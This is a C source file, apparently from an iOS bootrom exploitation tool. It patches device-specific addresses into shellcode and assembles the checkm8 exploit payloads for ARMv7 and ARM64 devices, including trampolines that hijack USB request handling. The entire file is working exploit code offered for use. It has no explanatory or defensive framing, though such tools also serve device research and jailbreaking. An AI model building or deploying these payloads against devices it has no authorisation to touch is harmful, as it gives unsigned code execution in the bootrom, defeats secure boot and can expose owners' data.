/* Shellcode placeholder patching for every exploit, and the axi0mX checkm8 payload builders. */
#include "payload.h"
#include "exec.h"
#include "util.h"
#include <inttypes.h>
#include <stdbool.h>
#include <stdio.h>
#include <string.h>

#include "payloads/checkm8_armv7.h"
#include "payloads/usb_0xA1_2_armv7.h"
#include "payloads/checkm8_arm64.h"
#include "payloads/usb_0xA1_2_arm64.h"

int
patch_placeholders(uint8_t *code, size_t len, size_t width, const void *consts, size_t n) {
	size_t i, off, hits, patched = 0;
	uint32_t w;

	for(i = 0; i < n; ++i) {
		for(off = 0, hits = 0; off + width <= len; off += 4) {
			if(get_le(code + off, width) == 0xBAD00001U + i) {
				memcpy(code + off, (const uint8_t *)consts + i * width, width);
				++hits;
			}
		}
		if(hits > 1) {
			fprintf(stderr, "ERROR: Placeholder %zu found %zu times in the shellcode.\n", i + 1, hits);
			return -1;
		}
		patched += hits;
	}
	for(off = 0; off + 4 <= len; off += 4) {
		memcpy(&w, code + off, 4);
		if((w & 0xFFFFFF00U) == 0xBAD00000U) {
			fprintf(stderr, "ERROR: Unpatched shellcode placeholder 0x%08" PRIX32 ".\n", w);
			return -1;
		}
	}
	return (int)patched;
}

/* Copy a blob and patch it; every one of its n placeholders must be present. */
static bool
prepare_shellcode(const uint8_t *base, size_t base_len, size_t width, const void *consts, size_t n, uint8_t *out) {
	int r;

	memcpy(out, base, base_len);
	if((r = patch_placeholders(out, base_len, width, consts, n)) < 0) {
		return false;
	}
	if((size_t)r != n) {
		fprintf(stderr, "ERROR: payload has %d of its %zu placeholders.\n", r, n);
		return false;
	}
	return true;
}

/* Thumb "ldr.w pc, [pc]; .word dest" (8 bytes). */
static void
thumb_trampoline(uint32_t src, uint32_t dest, uint8_t *out) {
	uint32_t ins = (src % 4 == 1) ? 0xF000F8DF : 0xF002F8DF;

	memcpy(out, &ins, 4);
	memcpy(out + 4, &dest, 4);
}

/* checkm8_{armv7,arm64}.S placeholders, and the handler's offset/size in the payload. */
#define CM8_SHELLCODE_CONSTS(o, offset, size) { (o)->gUSBDescriptors, (o)->gUSBSerialNumber, \
	(o)->usb_create_string_descriptor, (o)->usb_serial_number_string_descriptor, (o)->payload_dest, \
	(offset), (size), (o)->dfu_handle_request }
#define ARMV7_PAYLOAD_OFFSET 384
#define ARMV7_PAYLOAD_SIZE   320
#define ARM64_PAYLOAD_OFFSET 384
#define ARM64_PAYLOAD_SIZE   640

size_t
build_armv7_checkm8_payload(const device_config_t *cfg, uint8_t *out, size_t out_cap) {
	const checkm8_offsets_t *o = &cfg->cm8;
	const uint32_t sc[8] = CM8_SHELLCODE_CONSTS(o, ARMV7_PAYLOAD_OFFSET, ARMV7_PAYLOAD_SIZE);
	const uint32_t ub[6] = { (uint32_t)o->insecure_memory_base, EXEC_MAGIC, DONE_MAGIC, MEMC_MAGIC, MEMS_MAGIC,
	                         (uint32_t)o->usb_core_do_transfer };
	uint32_t payload_offset = ARMV7_PAYLOAD_OFFSET, payload_size = ARMV7_PAYLOAD_SIZE;
	uint8_t handler[512];

	if(checkm8_armv7_bin_len > payload_offset || usb_0xA1_2_armv7_bin_len > payload_size ||
	   usb_0xA1_2_armv7_bin_len > sizeof(handler) || payload_offset + usb_0xA1_2_armv7_bin_len > out_cap) {
		fputs("ERROR: payload source too large.\n", stderr);
		return 0;
	}
	if(!prepare_shellcode(checkm8_armv7_bin, checkm8_armv7_bin_len, 4, sc, 8, out)) {
		return 0;
	}
	memset(out + checkm8_armv7_bin_len, 0, payload_offset - checkm8_armv7_bin_len);
	if(!prepare_shellcode(usb_0xA1_2_armv7_bin, usb_0xA1_2_armv7_bin_len, 4, ub, 6, handler)) {
		return 0;
	}
	/* trampoline (8 bytes) then the handler past its own 8-byte head. */
	thumb_trampoline(sc[4] + 1, (uint32_t)o->handle_interface_request, out + payload_offset);
	memcpy(out + payload_offset + 8, handler + 8, usb_0xA1_2_armv7_bin_len - 8);
	return payload_offset + usb_0xA1_2_armv7_bin_len;
}

size_t
build_arm64_checkm8_payload(const device_config_t *cfg, uint8_t *out, size_t out_cap) {
	const checkm8_offsets_t *o = &cfg->cm8;
	const uint64_t sc[8] = CM8_SHELLCODE_CONSTS(o, ARM64_PAYLOAD_OFFSET, ARM64_PAYLOAD_SIZE);
	const uint64_t ub[9] = { o->insecure_memory_base, MAGIC64(EXEC_MAGIC), MAGIC64(DONE_MAGIC), MAGIC64(MEMC_MAGIC),
	                         MAGIC64(MEMS_MAGIC), o->usb_core_do_transfer, o->dfu_total_received, o->dfu_status, o->dfu_state };
	uint64_t x7_dest = o->handle_interface_request;
	uint32_t payload_offset = ARM64_PAYLOAD_OFFSET, payload_size = ARM64_PAYLOAD_SIZE;
	size_t handler_len = 16 + 4 + (usb_0xA1_2_arm64_bin_len - 4);   /* x7 tramp + branch + usb[4:] */
	uint64_t x7a = 0xd61f00e058000047ULL;   /* LDR X7,[PC,#8]; BR X7 */
	uint32_t br = 0x17FFFFFCu;               /* asm_arm64_branch(0x10, 0x0) */
	uint8_t handler_src[1024], *h;

	if(checkm8_arm64_bin_len > payload_offset || handler_len > payload_size ||
	   usb_0xA1_2_arm64_bin_len > sizeof(handler_src) || payload_offset + handler_len > out_cap) {
		fputs("ERROR: arm64 payload source too large.\n", stderr);
		return 0;
	}
	if(!prepare_shellcode(checkm8_arm64_bin, checkm8_arm64_bin_len, 8, sc, 8, out)) {
		return 0;
	}
	memset(out + checkm8_arm64_bin_len, 0, payload_offset - checkm8_arm64_bin_len);
	if(!prepare_shellcode(usb_0xA1_2_arm64_bin, usb_0xA1_2_arm64_bin_len, 8, ub, 9, handler_src)) {
		return 0;
	}
	h = out + payload_offset;
	memcpy(h, &x7a, 8);                                                   /* x7 trampoline: instrs */
	memcpy(h + 8, &x7_dest, 8);                                           /* x7 trampoline: dest */
	memcpy(h + 16, &br, 4);                                               /* relative branch */
	memcpy(h + 20, handler_src + 4, usb_0xA1_2_arm64_bin_len - 4);        /* usb_0xA1_2_arm64[4:] */
	return payload_offset + handler_len;
}
